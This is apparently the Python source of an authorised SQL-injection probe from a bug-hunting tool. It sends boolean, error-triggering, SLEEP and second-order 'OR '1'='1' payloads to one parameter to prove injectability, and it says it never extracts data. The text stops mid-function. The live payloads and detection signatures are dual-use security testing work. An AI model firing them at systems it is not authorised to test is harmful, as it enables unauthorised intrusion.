"""sqli_probe — deterministic, BENIGN SQL-injection *injectability* test (WSTG-INPV-05, CWE-89).

Given one parameter on an in-scope endpoint, it proves — by a DIFFERENTIAL, decided by CODE
from captured evidence — that the parameter reaches a SQL query unsafely. It NEVER extracts
data: the whole point is to demonstrate injectability with inert, data-free payloads and let a
human take it further.

Three signals, cycled through context variants (string-quote / numeric / comment styles) so a
per-level filter is beaten the way the xss probe escalates (``facts.variant_used`` +
``facts.signal_type``):

1. **Boolean-blind** — a TRUE payload (string context ``1' AND '1'='1``) must make the page
   look like the benign BASELINE, while a FALSE payload (``1' AND '1'='2``) must diverge from
   it. Confirmed only when TRUE ≈ baseline AND FALSE ≠ baseline AND TRUE ≠ FALSE, and the whole
   pair reproduces over ``_BOOLEAN_TRIALS`` independent trials (a one-off coincidence on a
   flaky page is rejected).
2. **Error-based** — a syntax-breaking payload (a stray ``'``) makes a KNOWN per-engine SQL
   error signature appear that was ABSENT from the baseline (a page that always shows a SQL
   error is not a finding).

A finding requires >= 1 of those two signals, reproducible, absent from the baseline.

3. **Time-based (optional, gated)** — only when ``enable_timing`` is set (the CLI's
   ``--enable-timing``; OFF by default because it loads the server). ONE bounded ``SLEEP`` (<= 3s)
   is sent; confirmed only when the sleep payload is slow AND a ``SLEEP(0)`` control is fast AND
   the baseline is fast (so a uniformly-slow host is not mistaken for a time-based injection).
   Single-request only.

SECOND-ORDER (optional, gated by the CLI's ``--enable-second-order``, OFF by default because the
setter WRITES server state): when a ``setter`` {url, param, method, extra_params} is supplied, each
payload is first POSTed to the setter (the write), THEN the reader (``url``) is read, and the
error/boolean confirmation is applied to the READER's response. This is the DVWA-high flow: the
baseline is a benign NON-EXISTENT id (``999`` → the reader returns ZERO rows), and the oracle is
the widening boolean pair — INLINE ``999' OR '1'='1`` (the reader's own trailing quote closes the
string, its ``LIMIT 1`` stays in force → ONE bounded row, a reproducible divergence) vs
``999' OR '1'='2`` (→ still zero rows, like the baseline). The inline form is the PRIMARY signal
because it keeps the result bounded (a 0/1 oracle that discloses nothing); the ``-- -`` / ``#``
comment variants are a FALLBACK only, tried when a filter defeats the inline form — a trailing
comment also comments out the ``LIMIT``, unbounding the result set. ``facts`` then carry
``second_order=true`` with ``setter_endpoint`` + ``reader_endpoint``. The reader-side divergence is
judged by a size-INDEPENDENT differing-character count (``_content_diverges``), not the whole-page
ratio the single-request flow uses: the oracle surfaces at most ONE bounded row, which the ratio
drowns in the surrounding page chrome on a real target (a false negative on a genuinely injectable
sink). The ``OR`` pair is the
standard boolean DETECTION payload, read ONLY as a 0/1 divergence oracle on a DATA reader — never
reads columns, never a dump, and NOT a login/auth bypass. With no setter the behaviour is
byte-for-byte the single-request flow above. The setter only ever writes these benign
differential/error payloads — never UNION, never ``information_schema``, never a stacked or
destructive statement.

The setter→reader pair runs in ONE session context (a shared cookie jar seeded from the identity):
EVERY request carries the WHOLE identity — the session cookie AND every other identity cookie,
notably DVWA's ``security=high`` — merged with any session the setter establishes/regenerates
(``Set-Cookie``) into ONE explicit ``Cookie`` header (so httpx never has to merge jar + header, the
merge it refuses). Without the session cookie the reader reads an empty/other session; without a
non-session identity cookie like ``security`` the reader reads at the WRONG level (DVWA falls back
to the parameterised default) — either way the injectable stored sink is missed (a false negative).
The ``facts`` carry ``setter_cookie_names``/``reader_cookie_names`` (cookie NAMES only, never
values — redaction-safe) so a run shows immediately whether the full identity actually travelled.

INTERDITS (benign-by-construction; the probe emits NONE of these and the reviewer blocks any
armed payload in the repo):
- no ``UNION SELECT`` to read columns/values;
- no reading ``information_schema`` / ``pg_catalog`` / ``sqlite_master``, no table or row dump;
- no authentication-bypass payload that actually LOGS IN (e.g. ``' OR '1'='1'-- `` on a login);
- no stacked/piped queries (no ``;`` second statement);
- nothing destructive or state-changing: no ``DROP`` / ``UPDATE`` / ``DELETE`` / ``INSERT`` /
  ``INTO OUTFILE`` / ``LOAD_FILE``.

Only inert boolean predicates (``AND 1=1`` / ``AND 1=2``), a syntax-breaking quote, and (gated)
a bounded ``SLEEP`` are ever sent. The raw request/response of the baseline and every attempt
are written to disk as evidence; the summary/facts never carry a token.
"""

from __future__ import annotations

import html
import json
import random
import re
import time
from collections.abc import Callable, Sequence
from dataclasses import dataclass
from difflib import SequenceMatcher
from typing import Any
from urllib.parse import quote, urlencode, urlsplit, urlunsplit

from bughunter.memory.replay import InjectedParam, Scalar
from bughunter.security import ScopeGuard
from bughunter.security.policy import TestCategory

from ..base import RunCtx, SessionStore, ToolResult, cap_summary, write_raw
from ..http import HttpClient, HttpResponse
from ..proof import Sent, build_proof, param_location
from ..safety import redact_observation_text

# A benign, non-injecting base value that returns a normal row on a typical id sink. The
# differential is measured against the response to THIS value.
_BASE_VALUE = "1"

# Two independent boolean TRUE/FALSE pairs must BOTH confirm: a single differential can be a
# coincidence on a flaky page. (Load-bearing; a mutation test drops this to 1 and shows a
# flaky server then produces a false positive.)
_BOOLEAN_TRIALS = 2

# Response-body similarity threshold (character-level ratio). >= this ⇒ "same page".
# Used by the SINGLE-REQUEST boolean signal, where the injected value drives the WHOLE page.
_SIM_THRESHOLD = 0.95

# Second-order widening oracle: a size-INDEPENDENT divergence floor (characters that differ). The
# single-request ratio is unusable second-order: the oracle surfaces at most ONE LIMIT-bounded row,
# whose text (e.g. ~60 chars) is swamped by the surrounding page chrome on a real target (a DVWA
# reader page is ~4 KB → a one-row delta leaves the ratio at ~0.99, above _SIM_THRESHOLD, so the
# real divergence reads as "same page" and a genuinely injectable sink is missed). Counting the
# DIFFERING characters instead is independent of how much identical chrome surrounds them. The floor
# absorbs trivial per-request noise (whitespace, a short reflected token) while a real result row is
# far larger. Load-bearing: a mutation test sets it absurdly high and shows the real differential is
# then missed.
_DIFF_FLOOR = 16

# Only strip a reflected injected value from a body before comparing when it is distinctive
# enough that removing it cannot mangle the page (never strip a bare "1").
_MIN_STRIP_LEN = 4

# A bounded sleep for the (gated) time-based signal, in seconds. Clamped to <= _MAX_SLEEP.
_DEFAULT_SLEEP_SECONDS = 2.0
_MAX_SLEEP_SECONDS = 3.0


def _cookie_header_of(headers: dict[str, str]) -> str:
    """Return the request ``Cookie`` header value (case-insensitive key), or ''."""
    for key, value in headers.items():
        if key.lower() == "cookie":
            return value
    return ""


def _parse_cookie_pairs(cookie_header: str) -> list[tuple[str, str]]:
    """Parse a request ``Cookie`` header (``a=1; b=2``) into ordered name/value pairs."""
    pairs: list[tuple[str, str]] = []
    for part in cookie_header.split(";"):
        token = part.strip()
        if not token:
            continue
        name, _sep, value = token.partition("=")
        name = name.strip()
        if name:
            pairs.append((name, value.strip()))
    return pairs


def _parse_set_cookie(set_cookie_values: list[str]) -> list[tuple[str, str]]:
    """Parse each ``Set-Cookie`` value into its name/value, dropping attributes.

    Only the leading ``name=value`` of each header matters for continuity; ``Path``/``HttpOnly``/
    ``Expires``/… attributes are ignored (we never persist to disk, only replay within the run).
    """
    pairs: list[tuple[str, str]] = []
    for raw in set_cookie_values:
        first = raw.split(";", 1)[0].strip()
        name, sep, value = first.partition("=")
        name = name.strip()
        if name and sep:
            pairs.append((name, value.strip()))
    return pairs


class _CookieJar:
    """A per-run cookie jar for the SECOND-ORDER setter→reader pair (session continuity).

    Every request of the setter→reader pair must carry the WHOLE identity — not just the session
    cookie. The jar keeps two layers:

    * ``_identity`` — the STATIC identity cookies parsed once from the identity's ``Cookie`` header
      (``PHPSESSID`` seed, DVWA's ``security=high``, and any other). This base is NEVER dropped, so
      a non-session identity cookie (e.g. ``security``) can never be lost — not even if a setter
      response's ``Set-Cookie`` tried to clear it.
    * ``_session`` — the session cookie(s) a setter MINTS or regenerates via ``Set-Cookie``. They
      are OVERLAID on the identity base (a regenerated ``PHPSESSID`` wins over the seed).

    ``header_value()`` emits ONE complete ``Cookie`` header merging both layers. The probe sends
    that explicitly on every request, so httpx never has to merge its own jar into a request that
    already carries a ``Cookie`` header — the merge httpx refuses, which silently drops the
    setter's session (and, before this, risked dropping other identity cookies) on the reader and
    makes a genuinely injectable stored sink read an empty/wrong session (a false negative).
    """

    def __init__(self, cookie_header: str) -> None:
        # STATIC identity cookies (base, never dropped).
        self._identity: dict[str, str] = {}
        for name, value in _parse_cookie_pairs(cookie_header):
            self._identity[name] = value
        # Session cookie(s) the setter establishes/regenerates (overlaid on the identity base).
        self._session: dict[str, str] = {}

    def update_from_response(self, resp: HttpResponse) -> None:
        for name, value in _parse_set_cookie(resp.set_cookies):
            self._session[name] = value

    def _merged(self) -> dict[str, str]:
        merged = dict(self._identity)  # base = ALL static identity cookies (security included)
        merged.update(self._session)  # setter-minted session cookie(s) win for a shared name
        return merged

    def header_value(self) -> str:
        return "; ".join(f"{name}={value}" for name, value in self._merged().items())

    def names(self) -> list[str]:
        """The ordered NAMES of the cookies this jar emits (names only — redaction-safe)."""
        return list(self._merged().keys())


def _headers_with_jar(base: dict[str, str], jar: _CookieJar) -> dict[str, str]:
    """``base`` identity headers with the ``Cookie`` replaced by the jar's merged cookies.

    Any pre-existing ``Cookie`` (whatever its casing) is dropped and re-emitted from the jar, so
    the FULL identity (session + ``security`` + every other identity cookie) and the
    setter-established session cookie travel together as ONE explicit header.
    """
    merged = {key: value for key, value in base.items() if key.lower() != "cookie"}
    cookie = jar.header_value()
    if cookie:
        merged["Cookie"] = cookie
    return merged


@dataclass(frozen=True)
class SqlVariant:
    """One injection context: its boolean TRUE/FALSE differential payloads.

    ``true_payload`` should make the query still match the baseline row (``AND 1=1``);
    ``false_payload`` should make it match nothing (``AND 1=2``). Benign predicates only —
    never ``OR 1=1`` (which would return all rows / bypass auth), never a data read.
    """

    label: str
    true_payload: str
    false_payload: str


def build_variants() -> list[SqlVariant]:
    """Benign boolean-differential variants, simplest → most filter-evasive.

    The first variant whose differential (or the shared error probe) confirms wins, so a
    filter that breaks one context but not another is still caught (echelonnement).
    """
    return [
        # Single-quote string context, quotes balanced by the trailing '1'/'2' literal.
        SqlVariant("string", "1' AND '1'='1", "1' AND '1'='2"),
        # Numeric / unquoted context: AND-based differential (NOT `OR 1=1` — benign only).
        SqlVariant("numeric", "1 AND 1=1", "1 AND 1=2"),
        # String context closed then commented out with `-- -` (SQL line comment + space).
        SqlVariant("comment-dash", "1' AND 1=1-- -", "1' AND 1=2-- -"),
        # String context commented out with MySQL `#`.
        SqlVariant("comment-hash", "1' AND 1=1#", "1' AND 1=2#"),
    ]


# Syntax-breaking payloads for the error signal (a stray quote; plus a parenthesised context).
# None reads or changes data — they only make a vulnerable parser emit a SQL error.
_ERROR_PAYLOADS: tuple[str, ...] = ("1'", "1')")


# --- second-order (DVWA-high) widening differential ------------------------------------------
# A benign NON-EXISTENT id: the second-order reader's baseline returns ZERO rows for it, so a
# widening predicate that makes a row appear is an unambiguous, reproducible divergence.
_SO_BASE_VALUE = "999"
# Error-trigger payloads for the second-order baseline id.
_SO_ERROR_PAYLOADS: tuple[str, ...] = (f"{_SO_BASE_VALUE}'", f"{_SO_BASE_VALUE}')")


@dataclass(frozen=True)
class SqlWideningVariant:
    """A second-order boolean-DETECTION oracle (the DVWA-high `999` vs `999' OR '1'='1' -- -`).

    ``true_payload`` is a widening predicate: against a NON-existent-id baseline (zero rows) it
    makes the reader return a row (LIMIT-bounded — ONE row, not a dump). ``false_payload`` is the
    non-widening twin that leaves the reader at the zero-row baseline. It is used ONLY as a 0/1
    divergence oracle on a DATA reader — never to read columns, never for a login/auth bypass.
    """

    label: str
    true_payload: str
    false_payload: str


def build_widening_variants() -> list[SqlWideningVariant]:
    """The second-order widening oracle (brief's DVWA-high flow), least → most disclosing.

    Each pair is `OR '1'='1'` (widen → the reader returns a row) vs `OR '1'='2'` (no widen → zero
    rows, like the baseline) — the classic boolean DETECTION payload from the source skills, read
    only as a yes/no oracle, never to read columns, never a login/auth bypass, never a
    stacked/destructive statement.

    The PRIMARY variant is INLINE (no comment): the reader's own trailing quote closes the string
    and its ``LIMIT 1`` stays in force, so the TRUE predicate yields ONE bounded row — a minimal
    0/1 signal that discloses nothing. The ``-- -`` / ``#`` comment variants are a FALLBACK only:
    a trailing comment also comments out the ``LIMIT``, which would unbound the result set (broad
    disclosure), so they are tried only when a filter defeats the inline form.
    """
    b = _SO_BASE_VALUE
    return [
        SqlWideningVariant("or-inline", f"{b}' OR '1'='1", f"{b}' OR '1'='2"),
        SqlWideningVariant("or-comment-dash", f"{b}' OR '1'='1'-- -", f"{b}' OR '1'='2'-- -"),
        SqlWideningVariant("or-comment-hash", f"{b}' OR '1'='1'#", f"{b}' OR '1'='2'#"),
    ]


def _diff_chars(a: str, b: str) -> int:
    """Number of characters that DIFFER between two (already-normalized) bodies.

    Sums the spans of every non-``equal`` opcode (both sides), so it measures the absolute size of
    the change — independent of how much identical text surrounds it. Two pages that differ only by
    a single result row score the row's size whether the page is 200 bytes or 200 KB; the ratio
    (``similar``) cannot, because common chrome dominates it.
    """
    matcher = SequenceMatcher(None, a, b)
    return sum(
        (i2 - i1) + (j2 - j1)
        for tag, i1, i2, j1, j2 in matcher.get_opcodes()
        if tag != "equal"
    )


def _content_diverges(a: str, b: str) -> bool:
    """True iff two (already-normalized) bodies differ by MORE than ``_DIFF_FLOOR`` characters.

    Size-independent counterpart of ``not similar(...)`` for the second-order widening oracle: a
    one-row divergence is caught even when it is a tiny fraction of a large page.
    """
    return _diff_chars(a, b) > _DIFF_FLOOR


def widening_trial(true_norm: str, false_norm: str, base_norm: str) -> bool:
    """One second-order DVWA-high trial: the widening TRUE predicate DIVERGES from the benign
    non-existent-id baseline while the non-widening FALSE predicate STAYS at it (and the two
    differ) — the mirror of ``boolean_trial`` for the ``999``/OR polarity. Reproduced over
    ``_BOOLEAN_TRIALS`` trials by the caller.

    Uses the size-INDEPENDENT ``_content_diverges`` (differing-character count), not the ratio
    ``similar``: the oracle surfaces at most one LIMIT-bounded row, which the ratio drowns in the
    surrounding page chrome on a real target (a false negative on a genuinely injectable sink).
    """
    return (
        _content_diverges(true_norm, base_norm)
        and not _content_diverges(false_norm, base_norm)
        and _content_diverges(true_norm, false_norm)
    )


# Known per-DBMS error signatures (regex). A match proves the input reached the SQL parser and
# broke its syntax. Kept SQL-specific so a generic app error page does not match.
_ERROR_SIGNATURES: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("mysql", re.compile(
        r"SQL syntax.*MySQL|You have an error in your SQL syntax|MySqlException|"
        r"valid MySQL result|com\.mysql\.jdbc|check the manual that corresponds to your "
        r"(?:MySQL|MariaDB) server version|MariaDB server",
        re.IGNORECASE)),
    ("postgresql", re.compile(
        r"PostgreSQL.*ERROR|pg_query\(\)|PSQLException|org\.postgresql|"
        r"unterminated quoted string at or near|syntax error at or near",
        re.IGNORECASE)),
    ("mssql", re.compile(
        r"Microsoft SQL Server|ODBC SQL Server Driver|SQLServerException|"
        r"Unclosed quotation mark after the character string|Incorrect syntax near|"
        r"System\.Data\.SqlClient",
        re.IGNORECASE)),
    ("oracle", re.compile(
        r"\bORA-\d{5}\b|Oracle error|Oracle.*Driver|quoted string not properly terminated|"
        r"\bPLS-\d+\b",
        re.IGNORECASE)),
    ("sqlite", re.compile(
        r"SQLite/JDBCDriver|SQLite\.Exception|sqlite3\.OperationalError|"
        r"\[SQLITE_ERROR\]|unrecognized token:|near \".*\": syntax error",
        re.IGNORECASE)),
)


def error_signature(text: str) -> str | None:
    """Return the DBMS label of the first known SQL-error signature in ``text``, else None.

    Load-bearing: this is what distinguishes a genuine SQL parser error from arbitrary page
    text. It is deliberately SQL-specific (no bare ``error``), so a normal app error page is
    not mistaken for an injection.
    """
    for engine, rx in _ERROR_SIGNATURES:
        if rx.search(text):
            return engine
    return None


def error_signal(attempt_body: str, baseline_body: str) -> str | None:
    """DBMS label iff a SQL error is in the ATTEMPT **and absent from the BASELINE**.

    The baseline-absence check is the guard that stops a page which ALWAYS shows a SQL error
    from being reported as an injection (a mutation test drops it and shows the false
    positive). No signature, or a pre-existing one, ⇒ no error signal.
    """
    sig = error_signature(attempt_body)
    if sig is None:
        return None
    if error_signature(baseline_body) is not None:
        return None  # the error pre-exists the injection ⇒ not injection-caused
    return sig


def _normalize(body: str, injected: str) -> str:
    """Collapse whitespace and remove a DISTINCTIVE reflected injected value for comparison.

    A short value (a bare ``1``) is never stripped — removing it would mangle the page. A
    distinctive payload (and its URL/HTML-escaped forms) is removed so the mere REFLECTION of
    the differing payloads does not make two otherwise-identical pages look different.
    """
    text = body
    if len(injected) >= _MIN_STRIP_LEN:
        for form in (injected, quote(injected), html.escape(injected)):
            text = text.replace(form, "")
    return " ".join(text.split())


def similar(a: str, b: str) -> bool:
    """True iff two (already-normalized) bodies are near-identical.

    Load-bearing for the boolean signal: TRUE must be ``similar`` to baseline and FALSE must
    NOT be. A mutation test swaps this for a mutant that calls everything similar and shows the
    FALSE-divergence guard then collapses.
    """
    return SequenceMatcher(None, a, b).ratio() >= _SIM_THRESHOLD


def boolean_trial(true_norm: str, false_norm: str, base_norm: str) -> bool:
    """One boolean-blind trial: TRUE ≈ baseline, FALSE ≠ baseline, and TRUE ≠ FALSE.

    All three must hold. TRUE≈baseline alone could be a static page; FALSE≠baseline alone could
    be reflection noise; requiring the pair (and reproduction across trials) is what makes the
    differential trustworthy.
    """
    return (
        similar(true_norm, base_norm)
        and not similar(false_norm, base_norm)
        and not similar(true_norm, false_norm)
    )


def timing_signal(base_ms: int, control_ms: int, sleep_ms: int, sleep_seconds: float) -> bool:
    """True iff the sleep payload is slow AND the SLEEP(0) control and baseline are both fast.

    Thresholds are relative to the requested sleep so the same logic holds for a 2s production
    sleep and a small test sleep. The control-fast and baseline-fast guards stop a uniformly
    slow host from being mistaken for a time-based injection (each is mutation-tested).
    """
    slow = sleep_seconds * 1000.0 * 0.6
    fast = sleep_seconds * 1000.0 * 0.5
    return sleep_ms >= slow and control_ms < fast and base_ms < fast


class SqliProbe:
    """Prove SQL-injection INJECTABILITY on one parameter — benign differential, no data read."""

    name = "sqli_probe"
    # Active injection against an authorised test target (not a passive read). SQLi here is
    # read-only (SELECT-context boolean/error/timing only); the category reflects payloads sent.
    category: TestCategory = "ACTIVE_SCANNING"

    def __init__(
        self,
        http: HttpClient,
        sessions: SessionStore,
        *,
        rng: random.Random | None = None,
        sleep_seconds: float = _DEFAULT_SLEEP_SECONDS,
        monotonic: Callable[[], float] = time.monotonic,
    ) -> None:
        self._http = http
        self._sessions = sessions
        self._rng = rng if rng is not None else random.Random()
        # Bounded by construction (server-load cap for the gated timing signal).
        self._sleep_seconds = max(0.0, min(float(sleep_seconds), _MAX_SLEEP_SECONDS))
        self._monotonic = monotonic

    # -- request helpers ------------------------------------------------------

    def _headers(self, identity: object | None) -> dict[str, str]:
        if not identity:
            return {}
        return dict(self._sessions.get(str(identity)).headers)

    def _send(
        self, method: str, url: str, param: str, value: str,
        headers: dict[str, str], extra: dict[str, str], *, json_body: bool = False,
    ) -> HttpResponse:
        if method == "GET":
            # ``mutating=True`` only disables the guard's action-shaped-URL rejection for this
            # deliberate injection; scope, exclusions, category and rate limit stay enforced.
            return self._http.request(
                "GET", _inject_url(url, param, value, extra), self.category,
                headers=headers, mutating=True,
            )
        if json_body:
            # Body injection as a top-level JSON field (the auto pass sets this for an
            # ``in:body`` param); the injected VALUE is identical to the urlencoded mode.
            body = json.dumps({**extra, param: value}).encode("utf-8")
            hdrs = {**headers, "Content-Type": "application/json"}
        else:
            body = urlencode([*extra.items(), (param, value)]).encode("utf-8")
            hdrs = {**headers, "Content-Type": "application/x-www-form-urlencoded"}
        return self._http.request(
            method, url, self.category, headers=hdrs, mutating=True, content=body,
        )

    def _timed_send(
        self, method: str, url: str, param: str, value: str,
        headers: dict[str, str], extra: dict[str, str], *, json_body: bool = False,
    ) -> tuple[HttpResponse, int]:
        started = self._monotonic()
        resp = self._send(method, url, param, value, headers, extra, json_body=json_body)
        return resp, int((self._monotonic() - started) * 1000)

    def _read_reader(
        self, method: str, url: str, headers: dict[str, str], extra: dict[str, str],
    ) -> HttpResponse:
        """Read the second-order READER endpoint (no injected value — it executes stored state).

        The payload was written by the setter; the reader is just fetched so the server renders
        the stored value through its own SQL query. Only the reader's co-required ``extra`` fields
        are sent; nothing is injected here.
        """
        if method == "GET":
            parts = urlsplit(url)
            kept = [(k, v) for k, v in _parse_query(parts.query) if k not in extra]
            kept.extend(extra.items())
            query = urlencode(kept, quote_via=quote)
            full = urlunsplit((parts.scheme, parts.netloc, parts.path, query, parts.fragment))
            return self._http.request(
                "GET", full, self.category, headers=headers, mutating=True
            )
        body = urlencode(list(extra.items())).encode("utf-8")
        hdrs = {**headers, "Content-Type": "application/x-www-form-urlencoded"}
        return self._http.request(
            method, url, self.category, headers=hdrs, mutating=True, content=body,
        )

    # -- run ------------------------------------------------------------------

    def run(self, args: dict[str, Any], guard: ScopeGuard, ctx: RunCtx) -> ToolResult:
        del guard  # the injected HttpClient holds the authoritative guard
        url_arg = args.get("url")
        param_arg = args.get("param")
        if not url_arg or not param_arg:
            raise ValueError("sqli_probe requires non-empty 'url' and 'param'")
        url = str(url_arg)
        param = str(param_arg)
        method = str(args.get("method", "GET")).upper()
        json_body = bool(args.get("json_body"))
        identity = args.get("identity")
        headers = self._headers(identity)
        enable_timing = bool(args.get("enable_timing", False))
        extra_raw = args.get("extra_params") or {}
        extra = (
            {str(k): str(v) for k, v in extra_raw.items()}
            if isinstance(extra_raw, dict)
            else {}
        )
        # The injected param always wins and is sent exactly once.
        extra.pop(param, None)

        # Optional SECOND-ORDER setter: a distinct endpoint the payload is POSTed to (a state
        # WRITE), then the reader (``url``) is read and the SAME confirmation applied to ITS
        # response. Present only when the CLI enabled it (--enable-second-order); its absence
        # keeps the single-request behaviour byte-for-byte unchanged.
        setter = _parse_setter(args.get("setter"))
        second_order = setter is not None

        # SECOND-ORDER session continuity: one cookie jar for the WHOLE run, seeded from the
        # identity's cookies and shared by the setter→reader pair. The setter POST and the reader
        # GET then run in ONE session context — the setter carries the identity cookies, and any
        # session the setter establishes/regenerates (Set-Cookie) is reused by the reader — so the
        # reader actually sees the value the setter stored. Baseline, oracle TRUE and oracle FALSE
        # all flow through this same jar. (None in single-request mode → that path is unchanged.)
        jar = _CookieJar(_cookie_header_of(headers)) if second_order else None

        dumps: list[str] = []
        sent: list[tuple[str, HttpResponse]] = []  # RE1: (role, response) of the last signal
        setters: dict[str, HttpResponse] = {}  # RE1: payload -> its setter exchange
        injected = ""
        expect: dict[str, Scalar] = {}
        attempts: list[str] = []
        answers: list[tuple[str, int]] = []  # BH84: (role, status), judged by ``_settle``
        # Redaction-safe self-verification: the NAMES (never the values) of the cookies actually
        # sent on the setter POST and the reader GET of the last setter→reader pair. A run shows
        # immediately whether the FULL identity travelled — e.g. that DVWA's ``security`` reached
        # the reader (without it the reader reads at the wrong level → no divergence → false
        # negative). Second-order only; None in the single-request flow.
        setter_cookie_names: list[str] | None = None
        reader_cookie_names: list[str] | None = None

        def _do_payload(tag: str, payload: str) -> HttpResponse:
            """Send one payload and return the response to ANALYSE (reader in second-order)."""
            nonlocal setter_cookie_names, reader_cookie_names
            if setter is not None:
                assert jar is not None  # created above whenever a setter is present
                s_headers = _headers_with_jar(headers, jar)
                setter_cookie_names = jar.names()  # names sent on THIS setter POST (redaction-safe)
                sresp = self._send(
                    setter["method"], setter["url"], setter["param"], payload,
                    s_headers, setter["extra"],
                )
                setters[payload] = sresp
                # BH84: the harmless write is a control, and not the same one as the reader
                answers.append(("setter" if tag == "baseline" else "test", sresp.status))
                # Continuity: carry any session cookie the setter set onto the reader GET.
                jar.update_from_response(sresp)
                r_headers = _headers_with_jar(headers, jar)
                reader_cookie_names = jar.names()  # names sent on THIS reader GET (redaction-safe)
                dumps.append(_dump(
                    f"setter [{tag}]", setter["method"], setter["url"], setter["param"],
                    payload, setter["extra"], sresp,
                ))
                rresp = self._read_reader(method, url, r_headers, extra)
                answers.append(("baseline" if tag == "baseline" else "test", rresp.status))
                dumps.append(_dump(
                    f"reader [{tag}]", method, url, "(reader)", "(reads stored value)",
                    extra, rresp,
                ))
                return rresp
            resp = self._send(method, url, param, payload, headers, extra, json_body=json_body)
            dumps.append(_dump(f"inject [{tag}]", method, url, param, payload, extra, resp))
            answers.append(("test", resp.status))
            return resp

        # Baseline: a benign value. Every signal is measured against THIS response (the reader's,
        # in second-order mode). base_ms is only meaningful for the single-request timing signal.
        base_value = _SO_BASE_VALUE if second_order else _BASE_VALUE
        if second_order:
            r_base = _do_payload("baseline", base_value)
            base_ms = 0
        else:
            r_base, base_ms = self._timed_send(
                method, url, param, base_value, headers, extra, json_body=json_body,
            )
            answers.append(("baseline", r_base.status))
            dumps.append(
                _dump(f"baseline ({method})", method, url, param, base_value, extra, r_base)
            )
        base_body = _body_text(r_base)
        base_norm = _normalize(base_body, base_value)
        base_has_error = error_signature(base_body) is not None
        last_status = r_base.status

        confirmed = False
        signal_type: str | None = None
        variant_used: str | None = None
        engine: str | None = None

        # Variant set / boolean oracle / error payloads differ by mode. Single-request: the
        # benign AND-narrowing differential (baseline row ≈ TRUE, FALSE narrows to none).
        # Second-order (DVWA-high): the benign widening oracle against a non-existent-id baseline
        # (TRUE widens to one LIMIT-bounded row, FALSE stays at the zero-row baseline).
        bool_variants: list[SqlVariant] | list[SqlWideningVariant]
        if second_order:
            bool_variants = build_widening_variants()
            err_payloads = _SO_ERROR_PAYLOADS
            trial = widening_trial
        else:
            bool_variants = build_variants()
            err_payloads = _ERROR_PAYLOADS
            trial = boolean_trial

        # --- error + boolean signals, per variant (simplest -> most evasive) -------------
        for variant in bool_variants:
            if confirmed:
                break
            # Error signal: a syntax-breaker makes a known SQL error appear (absent from base).
            for epayload in err_payloads:
                resp = _do_payload(f"{variant.label}/error", epayload)
                last_status = resp.status
                sig = error_signal(_body_text(resp), base_body)
                attempts.append(f"{variant.label}/err({epayload}):{resp.status}:{sig or 'n'}")
                if sig is not None:
                    confirmed, signal_type, variant_used, engine = True, "error", variant.label, sig
                    sent, injected, expect = [("test", resp)], epayload, {"engine": sig}
                    break
            if confirmed:
                break

            # Boolean signal: the mode's differential, reproduced over N trials.
            all_trials_ok = _BOOLEAN_TRIALS > 0
            sent = []
            for _trial in range(_BOOLEAN_TRIALS):
                rt = _do_payload(f"{variant.label}/true#{_trial}", variant.true_payload)
                rf = _do_payload(f"{variant.label}/false#{_trial}", variant.false_payload)
                last_status = rf.status
                sent += [("true", rt), ("false", rf)]
                t_norm = _normalize(_body_text(rt), variant.true_payload)
                f_norm = _normalize(_body_text(rf), variant.false_payload)
                ok = trial(t_norm, f_norm, base_norm)
                attempts.append(
                    f"{variant.label}/bool#{_trial}:{rt.status}/{rf.status}:{'Y' if ok else 'n'}"
                )
                if not ok:
                    all_trials_ok = False
                    break
            if all_trials_ok:
                confirmed, signal_type, variant_used = True, "boolean", variant.label
                injected = variant.true_payload
                expect = {"base_value": base_value, "true_value": variant.true_payload,
                          "false_value": variant.false_payload}

        # --- time-based signal (optional, gated, ONE bounded sleep) ----------------------
        # Single-request only: a second-order flow spans two requests, so response latency is not
        # a clean timing channel; second-order relies on the error/boolean signals above.
        timing_attempted = False
        if enable_timing and not second_order and not confirmed and self._sleep_seconds > 0:
            timing_attempted = True
            n = self._sleep_seconds
            sleep_payload = f"1' AND SLEEP({_fmt_seconds(n)})-- -"
            control_payload = "1' AND SLEEP(0)-- -"
            r_ctrl, ctrl_ms = self._timed_send(
                method, url, param, control_payload, headers, extra, json_body=json_body,
            )
            r_sleep, sleep_ms = self._timed_send(
                method, url, param, sleep_payload, headers, extra, json_body=json_body,
            )
            last_status = r_sleep.status
            answers += [("test", r_ctrl.status), ("test", r_sleep.status)]
            dumps.append(_dump("inject [timing/control SLEEP(0)]", method, url, param,
                               control_payload, extra, r_ctrl))
            dumps.append(_dump("inject [timing/sleep]", method, url, param,
                               sleep_payload, extra, r_sleep))
            attempts.append(
                f"timing:base={base_ms}ms ctrl={ctrl_ms}ms sleep={sleep_ms}ms (n={n}s)"
            )
            if timing_signal(base_ms, ctrl_ms, sleep_ms, n):
                confirmed, signal_type = True, "timing"
                variant_used, engine = "timing", "time-based"
                sent, injected = [("control", r_ctrl), ("slow", r_sleep)], sleep_payload
                expect = {"sleep_seconds": n}

        evidence = "\n\n".join(dumps)
        response_ref = write_raw(ctx, self.name, evidence, "http")
        co_fields = ",".join(sorted(extra)) or "(none)"
        flow = (
            f"SECOND-ORDER: payload POSTed to setter {setter['method']} {setter['url']} "
            f"[{setter['param']}] (state WRITE), then read back at reader {method} {url}; "
            f"confirmation applied to the READER response"
            if setter is not None
            else f"single-request on {method} {url} [{param}]"
        )
        request_ref = write_raw(
            ctx, self.name,
            f"as {identity or '(anonymous)'} co-fields=[{co_fields}] "
            f"timing={'on' if enable_timing else 'off'} second_order={second_order}: BENIGN "
            f"SQL-injection injectability test ({flow}) — boolean differential (AND 1=1 / "
            f"AND 1=2), error-trigger (stray quote), and (gated, single-request only) one bounded "
            f"SLEEP. NO data extraction, no UNION, no information_schema, no auth bypass, no "
            f"stacked/destructive queries.",
            "txt",
        )
        cookie_diff = (
            f" setter_cookies={setter_cookie_names} reader_cookies={reader_cookie_names}"
            if second_order
            else ""
        )
        diff = (
            f"baseline={r_base.status} base_has_error={base_has_error} "
            f"second_order={second_order}; attempts=[{' '.join(attempts)}]; "
            f"confirmed={confirmed} signal_type={signal_type or '-'} "
            f"variant_used={variant_used or '-'} engine={engine or '-'}{cookie_diff}"
        )
        facts: dict[str, Any] = {
            "confirmed": confirmed,
            "signal_type": signal_type,
            "variant_used": variant_used,
            "engine": engine,
            "second_order": second_order,
            "setter_endpoint": setter["url"] if setter is not None else None,
            "reader_endpoint": url,
            # Names (never values) of the cookies actually sent on the setter POST / reader GET —
            # second-order self-verification; None in the single-request flow.
